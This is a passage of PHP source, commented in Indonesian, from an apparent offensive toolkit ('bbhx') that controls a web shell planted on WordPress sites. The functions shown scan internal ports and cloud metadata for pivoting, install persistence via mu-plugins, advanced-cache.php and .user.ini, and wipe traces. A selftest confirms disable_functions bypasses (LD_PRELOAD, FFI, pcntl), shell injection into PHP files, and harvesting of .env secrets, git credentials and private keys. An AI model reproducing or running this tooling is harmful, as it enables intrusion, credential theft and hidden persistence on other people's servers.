    if ($cw) say(col('   cron W    ', 'br'), implode(', ', $cw), 'w');
    $pot = (array) ($j['potentials'] ?? []);
    if ($pot) {
        say(col('   peluang   ', 'br'), count($pot) . ' kandidat naik hak:', 'w');
        foreach ($pot as $p) say(col('      • ', 'g'), $p, 'w');
    } else {
        dim('   peluang   : tidak ada kandidat jelas dari checklist cepat');
    }
    if (!empty($j['env_secrets'])) dim('   env secret : ' . implode(', ', array_keys((array) $j['env_secrets'])));
    record('privesc', $j);
}

/** PIVOT: portscan loopback/SERVER_ADDR/gateway (+--hosts) + banner + metadata cloud + env + container. */
function cmd_pivot(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('pivot', null); exit(1); }
    $params = [];
    if (!empty($opts['hosts'])) $params['h'] = (string) $opts['hosts'];
    if (!empty($opts['ports'])) $params['p'] = (string) $opts['ports'];
    if (!empty($opts['no_meta'])) $params['meta'] = '0';
    list($j, $r) = shell_new_action($h, $shellUrl, 'pivot', $params);
    head('PIVOT');
    if (!is_array($j) || empty($j['ok'])) {
        bad('pivot gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        if (!is_array($j)) dim('pivot butuh payload shell v4 terbaru; upgrade dulu: action upgrade --force');
        record('pivot', is_array($j) ? $j : null);
        exit(1);
    }
    info('scan ' . implode(', ', (array) ($j['targets'] ?? [])) . ' | ' . count((array) ($j['ports'] ?? [])) . ' port | ' . (int) ($j['elapsed_ms'] ?? 0) . 'ms');
    $open = (array) ($j['open'] ?? []);
    if ($open) {
        ok(count($open) . ' port terbuka:');
        foreach ($open as $o) say(col('   ', 'g'), ($o['host'] ?? '?') . ':' . ($o['port'] ?? '?') . (!empty($o['banner']) ? '  ' . substr((string) $o['banner'], 0, 140) : ''), 'w');
    } else {
        dim('tidak ada port terbuka di daftar scan');
    }
    foreach ((array) ($j['metadata'] ?? []) as $m) {
        say(col('   metadata ', 'br'), ($m['name'] ?? '?') . ' ' . ($m['url'] ?? '') . ' -> HTTP ' . ($m['code'] ?? '?') . ' (' . strlen((string) ($m['body'] ?? '')) . ' b)', 'w');
        dim('      ' . substr(preg_replace('/\s+/', ' ', (string) ($m['body'] ?? '')), 0, 200));
    }
    $ev = (array) ($j['env_secrets'] ?? []);
    if ($ev) { say(col('   env secret', 'br'), implode(', ', array_keys($ev)), 'w'); foreach (array_slice($ev, 0, 10, true) as $k => $v) dim('      ' . $k . '=' . substr((string) $v, 0, 80)); }
    $ct = (array) ($j['container'] ?? []);
    if (!empty($ct['proc1_cgroup']) || !empty($ct['dockerenv'])) {
        say(col('   container ', 'br'), 'dockerenv=' . (!empty($ct['dockerenv']) ? 'ya' : 'tidak') . ' | /proc/1/cgroup: ' . substr(preg_replace('/\s+/', ' ', (string) ($ct['proc1_cgroup'] ?? '')), 0, 160), 'w');
    }
    record('pivot', $j);
}

/** PERSIST: mu-plugin + drop-in advanced-cache.php / .user.ini / cron (file asing gak ditimpa). */
function cmd_persist(Http $h, array $opts) {
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record('persist', null); if (!empty($opts['_soft'])) return false; exit(1); }
    $modes = trim((string) ($opts['op'] ?? ''));
    if ($modes === '') $modes = 'mu,dropin,ini,cron';
    $params = ['m' => $modes];
    if (!empty($opts['dir'])) $params['f'] = (string) $opts['dir'];
    list($j, $r) = shell_new_action($h, $shellUrl, 'persist', $params);
    head('PERSIST');
    if (!is_array($j) || empty($j['ok'])) {
        bad('persist gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        if (!is_array($j)) dim('persist butuh payload shell v4 terbaru; upgrade dulu: action upgrade --force');
        record('persist', is_array($j) ? $j : null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    if (!empty($j['path'])) ok('persist: ' . $j['path'] . ' (' . (int) ($j['bytes'] ?? 0) . ' byte)');
    foreach ((array) ($j['installed'] ?? []) as $it) {
        $tag = !empty($it['skipped']) ? col('  [~] ', 'y') : (empty($it['ok']) ? col('  [-] ', 'r') : col('  [+] ', 'g'));
        say($tag, ($it['mode'] ?? '?') . ': ' . ($it['path'] ?? $it['url'] ?? '') . (!empty($it['note']) ? ' — ' . $it['note'] : ''), 'w');
    }
    record('persist', $j);
    return true;
}

/** CLEANUP / WIPE: hapus persist, restore wp-config, user bbhx / wp_svc, komentar bbhx, file ekstra (+ shell sendiri kalau wipe). */
function cmd_cleanup_wipe(Http $h, array $opts, $wipe) {
    $action = $wipe ? 'wipe' : 'cleanup';
    if (empty($opts['force'])) {
        $msg = $action . ' hapus permanen di target (persist/user/komentar/shell) — tambah --force buat lanjut';
        bad($msg);
        record($action, ['ok' => false, 'error' => $msg]);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $shellUrl = shell_resolve($h, $opts);
    if (!$shellUrl) { bad('shell belum dapat (kasih -U/-P atau plugin vulnerable)'); record($action, null); if (!empty($opts['_soft'])) return false; exit(1); }
    $params = ['confirm' => '1'];
    if (!empty($opts['paths'])) $params['x'] = (string) $opts['paths'];
    list($j, $r) = shell_new_action($h, $shellUrl, $action, $params);
    head(strtoupper($action));
    if (!is_array($j) || empty($j['ok'])) {
        bad($action . ' gagal (code ' . $r['code'] . '): ' . (is_array($j) && isset($j['error']) ? $j['error'] : substr(trim($r['body']), 0, 160)));
        if (!is_array($j)) dim($action . ' butuh payload shell v4 terbaru; upgrade dulu: action upgrade --force');
        record($action, is_array($j) ? $j : null);
        if (!empty($opts['_soft'])) return false;
        exit(1);
    }
    $items = (array) ($j['items'] ?? []);
    if (!$items) ok('tidak ada jejak bbhx yang perlu dibersihkan');
    foreach ($items as $it) {
        $tag = !empty($it['skipped']) ? col('  [~] ', 'y') : (empty($it['ok']) ? col('  [-] ', 'r') : col('  [+] ', 'g'));
        say($tag, ($it['what'] ?? '?') . ': ' . ($it['detail'] ?? ''), 'w');
    }
    if ($wipe) {
        if (!empty($j['self_deleted'])) ok('shell dihapus: ' . ($j['self'] ?? ''));
        else warn('shell gagal dihapus otomatis: ' . ($j['self'] ?? '?') . ' (hapus manual)');
        // state lokal cuma nunjuk shell yang udah dihapus -> bersihin biar gak nyimpen URL mati
        $stNow = load_state($h->base);
        if (!empty($j['self_deleted']) && is_file(state_file($h->base))
            && (empty($stNow['shell']['url']) || (string) $stNow['shell']['url'] === $shellUrl)) {
            @unlink(state_file($h->base));
        }
    }
    record($action, $j);
    return true;
}

function cmd_selftest() {
    global $G;
    head('SELFTEST');
    $G['selftest_active'] = true;
    $G['selftest'] = ['checks' => []];
    // 1) version compare
    $a = version_compare('6.8', '6.8', '<=') && version_compare('6.9', '6.8', '>') && version_compare('2.4.1', '2.4', '>');
    $a ? ok('version_compare OK') : bad('version_compare SALAH');
    // 2) xmlrpc build + parse
    $xml = build_multicall([['admin', 'p@ss<w> & co'], ['b', 'c']]);
    $okBuild = has($xml, 'system.multicall') && has($xml, 'p@ss&lt;w&gt;');
    $okBuild ? ok('build_multicall OK') : bad('build_multicall');
    $fixture = '<?xml version="1.0"?><methodResponse><params><param><value><array><data>'
        . '<value><struct><member><name>isAdmin</name><value><boolean>1</boolean></value></member></struct></value>'
        . '<value><struct><member><name>faultCode</name><value><int>403</int></value></member>'
        . '<member><name>faultString</name><value><string>Incorrect username or password.</string></value></member></struct></value>'
        . '</data></array></value></param></params></methodResponse>';
    $res = parse_multicall($fixture);
    $okParse = is_array($res) && count($res) === 2 && $res[0]['ok'] === true && $res[1]['ok'] === false;
    $okParse ? ok('parse_multicall OK') : bad('parse_multicall: ' . var_export($res, true));
    // 3) shell code lint
    $f = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_shell.php';
    file_put_contents($f, shell_code());
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f) . ' 2>&1', $o1, $rc1);
    $rc1 === 0 ? ok('shell_code lint OK') : bad('shell_code lint: ' . implode("\n", $o1));
    // 4) editor snippet lint
    $f2 = $f . '2';
    file_put_contents($f2, "<?php echo 1; ?>" . editor_snippet());
    exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f2) . ' 2>&1', $o2, $rc2);
    $rc2 === 0 ? ok('editor_snippet lint OK') : bad('editor_snippet lint: ' . implode("\n", $o2));
    // 5) manual zip
    $zp = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest.zip';
    zip_store_manual($zp, [['a/b.txt', 'hello']]);
    (is_file($zp) && filesize($zp) > 40) ? ok('manual zip OK (' . filesize($zp) . ' bytes)') : bad('manual zip');
    // 6) plugin zip + lint isi plugin (header + shell code)
    $pz = plugin_zip_file();
    $okZip = is_file($pz) && filesize($pz) > 100 && class_exists('ZipArchive');
    if ($okZip) {
        $z = new ZipArchive();
        $okZip = ($z->open($pz) === true);
        $main = $okZip ? $z->getFromName('bbhxshell/bbhxshell.php') : false;
        if ($okZip) $z->close();
        if ($main !== false) {
            $f3 = $f . '3';
            file_put_contents($f3, $main);
            exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($f3) . ' 2>&1', $o3, $rc3);
            $okZip = ($rc3 === 0);
            if ($rc3 !== 0) bad('plugin_zip_file lint: ' . implode("\n", $o3));
        } else { $okZip = false; }
    }
    $okZip ? ok('plugin_zip_file OK (' . filesize($pz) . ' bytes, lint bersih)') : bad('plugin_zip_file');
    // 6b) shell v4: penanda payload + kunci panel + bypass (pcntl/ffi/com/ld_preload), aksi WP lanjutan, helper URL, runtime
    $sc = shell_code();
    $kk = shell_key();
    $ldp = shell_ldpreload_b64();
    $okScV4 = has($sc, "define('BBHX_KEY', '" . $kk . "')") && !has($sc, '__BBHX_KEY__') && !has($sc, '__BBHX_LDP__')
        && has($sc, "'shell_version' => 4") && has($sc, "'key_required'") && has($sc, "'bypass' => [")
        && has($sc, 'function bbhx_s_exec(') && has($sc, 'proc_open') && has($sc, 'bbhx_s_exec_ffi') && has($sc, 'bbhx_s_exec_com')
        && has($sc, 'bbhx_s_exec_pcntl') && has($sc, 'pcntl_exec') && has($sc, 'bbhx_s_exec_ldpreload') && has($sc, 'LD_PRELOAD=')
        && $ldp !== '' && has($sc, $ldp) && has($sc, 'function bbhx_s_ldp_ready()')
        && has($sc, "hash_equals((string) BBHX_KEY, bbhx_s_p('k'))")
        && has($sc, "function U(q){return B+'?bbhx='+q+(K?'&k='+encodeURIComponent(K):'')}")
        && has($sc, "if (\$act === 'panel')") && has($sc, "if (\$act === 'sql')") && has($sc, "if (\$act === 'persist')")
        && has($sc, "if (\$act === 'selfdestruct')") && has($sc, "if (\$act === 'dump')") && has($sc, "if (\$act === 'wpadmin')")
        && has($sc, "if (\$act === 'wpplugins')") && has($sc, "if (\$act === 'wpcli')")
        && has($sc, "if (\$act === 'wpusers')") && has($sc, "if (\$act === 'wpuserdel')") && has($sc, "if (\$act === 'wpplugin')")
        && has($sc, "if (\$act === 'wpthemes')") && has($sc, "if (\$act === 'wpposts')") && has($sc, "if (\$act === 'wppost')") && has($sc, "if (\$act === 'wpconfig')")
        && has($sc, 'function bbhx_s_wpconfig_set(') && has($sc, 'function bbhx_s_wpplugin(') && has($sc, 'function bbhx_s_wppost(')
        && has($sc, 'function bbhx_s_harvest(') && has($sc, 'function bbhx_s_privesc(') && has($sc, 'function bbhx_s_pivot(')
        && has($sc, 'function bbhx_s_persist_full(') && has($sc, 'function bbhx_s_cleanup(') && has($sc, 'function bbhx_s_env_secrets(')
        && has($sc, "if (\$act === 'harvest')") && has($sc, "if (\$act === 'privesc')") && has($sc, "if (\$act === 'pivot')")
        && has($sc, "if (\$act === 'cleanup' || \$act === 'wipe')") && has($sc, "if (bbhx_s_p('confirm') !== '1') bbhx_s_json(['ok' => false, 'error' => 'tambah &confirm=1")
        && has($sc, '<title>bbhx panel</title>') && has($sc, 'data-t="wp"') && has($sc, "U('wpusers')") && has($sc, "U('wpconfig')");
    $okScV4 = $okScV4 && has(shell_code('kabc'), "define('BBHX_KEY', 'kabc')") && has(shell_code(''), "define('BBHX_KEY', '')");
    $okScV4 ? ok('shell_code v4 OK (kunci panel, exec+pcntl/ffi/com/ld_preload, aksi WP lengkap, panel tab WordPress, blob .so tertanam)')
        : bad('shell_code v4: penanda payload hilang');
    $stmp = shell_stamp(['url' => 'http://x/s.php'], 'kstamp');
    ($stmp['key'] === 'kstamp' && $stmp['sv'] === 4) ? ok('shell_stamp OK (key + sv=4)') : bad('shell_stamp salah');
    $okUrlAct = shell_url_action('http://x/s.php', 'sql', ['q' => 'SELECT 1', 'x' => '']) === 'http://x/s.php?bbhx=sql&q=SELECT+1'
        && shell_url_action('http://x/s.php?a=1', 'panel') === 'http://x/s.php?a=1&bbhx=panel'
        && shell_url_action('http://x/s.php', 'panel', ['k' => 'abc']) === 'http://x/s.php?bbhx=panel&k=abc';
    $okUrlAct ? ok('shell_url_action OK (query builder ? / &, param k)') : bad('shell_url_action salah');
    // verify_shell anti false-positive: 404 page yang mantulin query `?bbhx=echo BBHX_OK` gak boleh dianggap shell
    $vp = verify_shell_probe(new Http('http://x'), 'http://x/bbhx1/bbhx.php');
    $vq = [];
    parse_str((string) parse_url($vp['url'], PHP_URL_QUERY), $vq);
    $vCode = isset($vq['c']) ? base64_decode($vq['c'], true) : '';
    $okVp = has($vp['url'], 'bbhx=php') && !has($vp['url'], $vp['token'])
        && is_string($vCode) && has($vCode, $vp['token']) && has($vCode, 'echo ')
        && verify_shell_body_ok('BBHX_OK') && verify_shell_body_ok("BBHX_OK\r\n")
        && !verify_shell_body_ok('<html><head><link rel="canonical" href="http://x/a.php?bbhx=echo%20BBHX_OK"></head><body>Halaman ini tidak ada. Alamatnya mungkin salah ketik atau halamannya sudah dipindah.</body></html>')
        && !verify_shell_body_ok('Halaman ini tidak ada: /a.php?bbhx=echo%20BBHX_OK')
        && !verify_shell_body_ok('echo BBHX_OK');
    $okVp ? ok('verify shell anti false-positive OK (aksi php + token acak gak ada di URL, body 404 yg mantulin query ditolak)')
        : bad('verify shell probe: ' . json_encode([$vp, $vCode]));
    $wpsSub = wps_candidates(new Http('http://h/blog'), 'http://h/blog/wp-content/plugins/wp-symposium/server/php/', 'bbhxabc', 'bbhx.php');
    $wpsRoot = wps_candidates(new Http('http://h'), 'http://h/wp-content/plugins/wp-symposium/server/php/', 'bbhxabc', 'bbhx.php');
    $okWps = in_array('http://h/bbhxabc/bbhx.php', $wpsSub, true)
        && in_array('http://h/blog/bbhxabc/bbhx.php', $wpsSub, true)
        && in_array('http://h/blog/wp-content/plugins/wp-symposium/server/php/bbhxabc/bbhx.php', $wpsSub, true)
        && in_array('http://h/bbhxabc/bbhx.php', $wpsRoot, true)
        && count($wpsSub) === count(array_unique($wpsSub)) && count($wpsSub) >= 8;
    $okWps ? ok('wp-symposium kandidat cwd OK (script dir, root WP, root host/ancestor utk WP subdir, wp-admin/wp-content/plugins/uploads)')
        : bad('wps_candidates: ' . json_encode($wpsSub));
    $snip = editor_inline_snippet();
    $inj1 = inject_snippet("<?php\ndeclare(strict_types=1);\nfunction bbhx_keep_me() {}\n");
    $inj2 = inject_snippet("no php tag here");
    $okInj = starts_with($snip, "\n") && !has($snip, '<?php') && has($snip, 'function bbhx_s_exec(')
        && starts_with($inj1, "<?php\ndeclare(strict_types=1);") && has($inj1, 'function bbhx_s_exec(') && has($inj1, 'function bbhx_keep_me()')
        && has($inj2, "no php tag here\n<?php") && has($inj2, 'function bbhx_s_exec(');
    foreach ([$inj1, $inj2] as $k => $injCode) {
        if (!$okInj) break;
        $fi = $f . 'inj' . $k;
        file_put_contents($fi, $injCode);
        $oi = []; $rci = 1;
        exec(escapeshellarg(PHP_BINARY) . ' -l ' . escapeshellarg($fi) . ' 2>&1', $oi, $rci);
        if ($rci !== 0) { $okInj = false; bad('inject_snippet lint: ' . implode("\n", $oi)); }
        @unlink($fi);
    }
    $okInj ? ok('inject_snippet OK (setelah declare, file tanpa <?php, lint bersih)') : bad('inject_snippet / editor_inline_snippet');
    $tmpPayload = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_payload.php';
    $run = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_run.php';
    file_put_contents($tmpPayload, $sc);
    $mkRun = function ($get) use ($run, $tmpPayload) {
        file_put_contents($run, '<?php $_GET = ' . var_export($get, true) . '; include ' . var_export($tmpPayload, true) . ';');
    };
    $mkRun(['bbhx' => 'info']);
    $oI = []; $rcI = 1;
    exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($run) . ' 2>&1', $oI, $rcI);
    $ji = json_decode(implode("\n", $oI), true);
    $mkRun(['bbhx' => 'panel']);
    $oP0 = []; $rcP0 = 1;
    exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($run) . ' 2>&1', $oP0, $rcP0);
    $ht0 = implode("\n", $oP0);
    $mkRun(['bbhx' => 'panel', 'k' => $kk]);
    $oP = []; $rcP = 1;
    exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($run) . ' 2>&1', $oP, $rcP);
    $ht = implode("\n", $oP);
    $mkRun(['bbhx' => 'echo STS_V3_OK']);
    $oC = []; $rcC = 1;
    exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($run) . ' 2>&1', $oC, $rcC);
    $hc = trim(implode("\n", $oC));
    $okRunV4 = is_array($ji) && !empty($ji['ok']) && ($ji['info']['php'] ?? '') === PHP_VERSION
        && ($ji['info']['shell_version'] ?? 0) === 4 && ($ji['info']['key_required'] ?? 0) === 1
        && !empty($ji['info']['exec_engine']) && array_key_exists('ffi', $ji['info']['ext'] ?? [])
        && isset($ji['info']['bypass']['pcntl_exec'], $ji['info']['bypass']['ld_preload'], $ji['info']['bypass']['ffi'], $ji['info']['bypass']['com'])
        && has($ht0, '403 Forbidden') && !has($ht0, '<title>bbhx panel</title>')
        && $rcP === 0 && has($ht, '<title>bbhx panel</title>') && has($ht, "U('sql')") && has($ht, "var K='" . $kk . "'")
        && has($ht, "U('wpusers')") && has($ht, "U('wpconfig')") && $hc === 'STS_V3_OK';
    $okRunV4 ? ok('shell v4 runtime OK (info shell_version=4 + bypass + panel 403 tanpa k + panel HTML dgn k + tab WP + raw cmd tanpa k)') : bad('shell v4 runtime: ' . substr(implode("\n", $oI), 0, 160) . ' | panel0=' . substr($ht0, 0, 60) . ' | cmd=' . $hc);
    @unlink($run); @unlink($tmpPayload);
    // 6c) runtime v4: wpconfig get/set/restore di wp-config palsu + aksi WP tanpa WordPress -> error jujur
    $wd = sys_get_temp_dir() . DIRECTORY_SEPARATOR . 'bbhx_selftest_wp';
    @mkdir($wd, 0777, true);
    $fakeCfg = "<?php\ndefine( 'DB_NAME', 'wptest' );\ndefine( 'DB_USER', 'u' );\ndefine( 'DB_PASSWORD', 'p' );\ndefine( 'DB_HOST', 'localhost' );\n\$table_prefix = 'wp_';\n/* That's all, stop editing! Happy publishing. */\nrequire_once ABSPATH . 'wp-settings.php';\n";
    file_put_contents($wd . '/wp-config.php', $fakeCfg);
    @unlink($wd . '/wp-config.php.bbhx-bak');
    $pdir = $wd . '/payload_wp.php';
    file_put_contents($pdir, $sc);
    $runWp = $wd . '/run.php';
    $mkWp = function ($get) use ($runWp, $pdir) {
        file_put_contents($runWp, '<?php $_GET = ' . var_export($get, true) . '; include ' . var_export($pdir, true) . ';');
    };
    $execRun = function ($runFile) {
        $o = []; $rc = 1;
        exec(escapeshellarg(PHP_BINARY) . ' ' . escapeshellarg($runFile) . ' 2>&1', $o, $rc);
        return [implode("\n", $o), $rc];
    };
    $mkWp(['bbhx' => 'wpconfig']);
    list($oW0) = $execRun($runWp);
    $jw0 = json_decode($oW0, true);
    $mkWp(['bbhx' => 'wpconfig', 'set' => 'BBHX_FLAG', 'val' => "a'b"]);
    list($oW1) = $execRun($runWp);
    $jw1 = json_decode($oW1, true);
    $cfgAfter = (string) @file_get_contents($wd . '/wp-config.php');
    $mkWp(['bbhx' => 'wpconfig', 'set' => 'DB_NAME', 'val' => 'ganti']);
    list($oW2) = $execRun($runWp);
    $jw2 = json_decode($oW2, true);
    $cfgAfter2 = (string) @file_get_contents($wd . '/wp-config.php');
    $bakAfterSet = is_file($wd . '/wp-config.php.bbhx-bak');
    $mkWp(['bbhx' => 'wpconfig', 'restore' => '1']);
    list($oW3) = $execRun($runWp);
    $jw3 = json_decode($oW3, true);
    $cfgRestored = (string) @file_get_contents($wd . '/wp-config.php');
    clearstatcache();
    $mkWp(['bbhx' => 'wpposts', 'type' => 'post']);
    list($oW4, $rcW4) = $execRun($runWp);
    $jw4 = json_decode($oW4, true);
    $mkWp(['bbhx' => 'wpplugin', 'op' => 'bogus']);
    list($oW5) = $execRun($runWp);
    $jw5 = json_decode($oW5, true);
    $okWpCfg = is_array($jw0) && !empty($jw0['ok']) && ($jw0['defines']['DB_NAME'] ?? '') === 'wptest' && ($jw0['table_prefix'] ?? '') === 'wp_' && !empty($jw0['writable'])
        && is_array($jw1) && !empty($jw1['ok']) && ($jw1['action'] ?? '') === 'added' && ($jw1['key'] ?? '') === 'BBHX_FLAG'
        && has($cfgAfter, "define( 'BBHX_FLAG', 'a\\'b' );") && strpos($cfgAfter, "define( 'BBHX_FLAG'") < strpos($cfgAfter, 'stop editing')
        && $bakAfterSet && !is_file($wd . '/wp-config.php.bbhx-bak')
        && is_array($jw2) && !empty($jw2['ok']) && ($jw2['action'] ?? '') === 'replaced'
        && has($cfgAfter2, "define( 'DB_NAME', 'ganti' );") && substr_count($cfgAfter2, "define( 'DB_NAME'") === 1
        && is_array($jw3) && !empty($jw3['ok']) && $cfgRestored === $fakeCfg && !is_file($wd . '/wp-config.php.bbhx-bak')
        && is_array($jw4) && empty($jw4['ok']) && has((string) ($jw4['error'] ?? ''), 'wp-load.php')
        && is_array($jw5) && empty($jw5['ok']) && has((string) ($jw5['error'] ?? ''), 'op harus');
    $okWpCfg ? ok('shell v4 wpconfig runtime OK (get defines, set tambah/replace + escape kutip + backup, restore, aksi WP tanpa WP -> error jujur)')
        : bad('shell v4 wpconfig runtime: ' . json_encode([$jw0, $jw1, $jw2, $jw3, $jw4, $jw5, $cfgAfter2]));
    // 6c2) runtime aksi post-exploit: harvest / privesc / pivot / persist / cleanup / wipe
    $runWpCwd = $wd . '/run_cwd.php';
    $mkCwd = function ($get, $target = null) use ($wd, $pdir, $runWpCwd) {
        $inc = $target !== null ? $target : $pdir;
        file_put_contents($runWpCwd, '<?php chdir(' . var_export($wd, true) . '); $_SERVER["DOCUMENT_ROOT"] = ' . var_export($wd, true) . '; $_GET = ' . var_export($get, true) . '; include ' . var_export($inc, true) . ';');
    };
    @mkdir($wd . '/.git', 0777, true);
    file_put_contents($wd . '/.env', "APP_ENV=prod\nDB_PASSWORD=envsecret123\nSTRIPE_SECRET=sk_test_abc\n");
    file_put_contents($wd . '/.git/config', "[remote \"origin\"]\n\turl = https://user:p4ss@github.com/org/repo.git\n");
    file_put_contents($wd . '/id_rsa', "-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----\n");
    file_put_contents($wd . '/backup.sql', "SELECT 1;\n");
    $mkCwd(['bbhx' => 'harvest']);
    list($oH) = $execRun($runWpCwd);
    $jh = json_decode($oH, true);
    $hPaths = function ($arr) { $o = []; foreach ((array) $arr as $e) $o[] = str_replace('\\', '/', (string) ($e['path'] ?? '')); return $o; };
    $hEnvP = $hPaths($jh['env'] ?? []);
    $hKeyP = $hPaths($jh['keys'] ?? []);
    $okHarvest = is_array($jh) && !empty($jh['ok'])
        && !empty($jh['wp_config']['found']) && ($jh['wp_config']['table_prefix'] ?? '') === 'wp_'
        && ($jh['wp_config']['secrets']['DB_PASSWORD'] ?? '') === 'p' && ($jh['wp_config']['secrets']['AUTH_KEY'] ?? '') === ''
        && isset($jh['db']) && array_key_exists('users', (array) $jh['db']) && empty($jh['db']['ok'])
        && count($hEnvP) === 1 && has($hEnvP[0], '/.env') && ($jh['env'][0]['vars']['STRIPE_SECRET'] ?? '') === 'sk_test_abc'
        && count((array) ($jh['git'] ?? [])) === 1 && !empty($jh['git'][0]['has_credentials']) && has(implode(',', (array) $jh['git'][0]['remotes']), 'user:***@')
        && !has(implode(',', (array) $jh['git'][0]['remotes']), 'p4ss')
        && count($hKeyP) === 1 && !empty($jh['keys'][0]['private'])
        && count((array) ($jh['backups'] ?? [])) === 1 && has((string) ($jh['backups'][0]['path'] ?? ''), 'backup.sql');
    $okHarvest ? ok('shell v4 harvest runtime OK (wp-config defines+secrets, .env, .git/config creds dimask, private key, backup)')
        : bad('shell v4 harvest runtime: ' . json_encode([$jh, $oH], JSON_UNESCAPED_SLASHES));
    $mkCwd(['bbhx' => 'privesc']);
    list($oPv) = $execRun($runWpCwd);
    $jpv = json_decode($oPv, true);
    $okPriv = is_array($jpv) && !empty($jpv['ok']) && ($jpv['user'] ?? '') !== '' && is_array($jpv['potentials'] ?? null)
        && in_array('wp-config.php writable (bisa edit define / inject)', (array) ($jpv['potentials'] ?? []), true)
        && array_key_exists('suid', (array) $jpv) && array_key_exists('env_secrets', (array) $jpv);
    $okPriv ? ok('shell v4 privesc runtime OK (user, checklist, wp-config writable terdeteksi)')
        : bad('shell v4 privesc runtime: ' . json_encode([$jpv, $oPv], JSON_UNESCAPED_SLASHES));
    $mkCwd(['bbhx' => 'pivot', 'p' => '1', 'meta' => '0']);
    list($oPv2) = $execRun($runWpCwd);
    $jpv2 = json_decode($oPv2, true);
    $okPivot = is_array($jpv2) && !empty($jpv2['ok']) && in_array('127.0.0.1', (array) ($jpv2['targets'] ?? []), true)
        && is_array($jpv2['open'] ?? null) && is_array($jpv2['ports'] ?? null) && isset($jpv2['elapsed_ms'], $jpv2['metadata'], $jpv2['container'])
        && ($jpv2['ports'][0] ?? 0) === 1;
    $okPivot ? ok('shell v4 pivot runtime OK (target loopback, daftar port, hasil scan, metadata/container kosong dgn meta=0)')
        : bad('shell v4 pivot runtime: ' . json_encode([$jpv2, $oPv2], JSON_UNESCAPED_SLASHES));
    $muP = $wd . '/wp-content/mu-plugins/bbhx-persist.php';
    $dpP = $wd . '/wp-content/advanced-cache.php';
    $iniP = $wd . '/.user.ini';
    $mkCwd(['bbhx' => 'persist']);
    list($oPe) = $execRun($runWpCwd);
    $jpe = json_decode($oPe, true);
    $peModes = []; foreach ((array) ($jpe['installed'] ?? []) as $it) $peModes[$it['mode'] ?? '?'] = !empty($it['ok']);
    $okPersist = is_array($jpe) && !empty($jpe['ok']) && ($jpe['path'] ?? '') === $muP && (int) ($jpe['bytes'] ?? 0) > 1000
        && is_file($muP) && filesize($muP) === (int) $jpe['bytes'] && is_file($dpP) && is_file($iniP)
        && !empty($peModes['mu']) && !empty($peModes['dropin']) && !empty($peModes['user.ini'])
        && has((string) @file_get_contents($dpP), 'bbhx-persist') && has((string) @file_get_contents($iniP), 'auto_prepend_file=');
    $okPersist ? ok('shell v4 persist runtime OK (mu-plugin + advanced-cache.php + .user.ini, ukuran cocok)')
        : bad('shell v4 persist runtime: ' . json_encode([$jpe, is_file($muP), is_file($dpP), is_file($iniP)], JSON_UNESCAPED_SLASHES));
    file_put_contents($wd . '/wp-config.php.bbhx-bak', $fakeCfg);
    file_put_contents($wd . '/wp-config.php', "<?php // modified\n");
    file_put_contents($wd . '/extra.txt', 'x');
    $mkCwd(['bbhx' => 'cleanup']);
    list($oCl0) = $execRun($runWpCwd);
    $jcl0 = json_decode($oCl0, true);
    $mkCwd(['bbhx' => 'cleanup', 'confirm' => '1', 'x' => 'extra.txt']);
    list($oCl) = $execRun($runWpCwd);
    $jcl = json_decode($oCl, true);
    clearstatcache();
    $clWhat = []; foreach ((array) ($jcl['items'] ?? []) as $it) $clWhat[$it['what'] ?? '?'] = !empty($it['ok']);
    $cfgRestored2 = (string) @file_get_contents($wd . '/wp-config.php');
    $okClean = is_array($jcl0) && empty($jcl0['ok']) && has((string) ($jcl0['error'] ?? ''), 'confirm=1')
        && is_array($jcl) && !empty($jcl['ok']) && (int) ($jcl['failed'] ?? -1) === 0 && empty($jcl['wipe'])
        && !is_file($muP) && !is_file($dpP) && !is_file($iniP) && !is_file($wd . '/extra.txt') && !is_file($wd . '/wp-config.php.bbhx-bak')
        && $cfgRestored2 === $fakeCfg && !empty($clWhat['mu-plugin']) && !empty($clWhat['dropin']) && !empty($clWhat['user.ini'])
        && !empty($clWhat['wpconfig']) && !empty($clWhat['file']);
    $okClean ? ok('shell v4 cleanup runtime OK (confirm wajib, hapus persist + file ekstra, restore wp-config .bbhx-bak)')
        : bad('shell v4 cleanup runtime: ' . json_encode([$jcl0, $jcl, $cfgRestored2 === $fakeCfg, $clWhat], JSON_UNESCAPED_SLASHES));
    $pwipe = $wd . '/wipe_me.php';
    file_put_contents($pwipe, $sc);
    $mkCwd(['bbhx' => 'wipe', 'confirm' => '1'], $pwipe);
    list($oWi) = $execRun($runWpCwd);
    $jwi = json_decode($oWi, true);
    $okWipe = is_array($jwi) && !empty($jwi['ok']) && !empty($jwi['wipe']) && !empty($jwi['self_deleted']) && !is_file($pwipe);
    $okWipe ? ok('shell v4 wipe runtime OK (self_deleted=true + file shell terhapus)')
        : bad('shell v4 wipe runtime: ' . json_encode([$jwi, is_file($pwipe)], JSON_UNESCAPED_SLASHES));
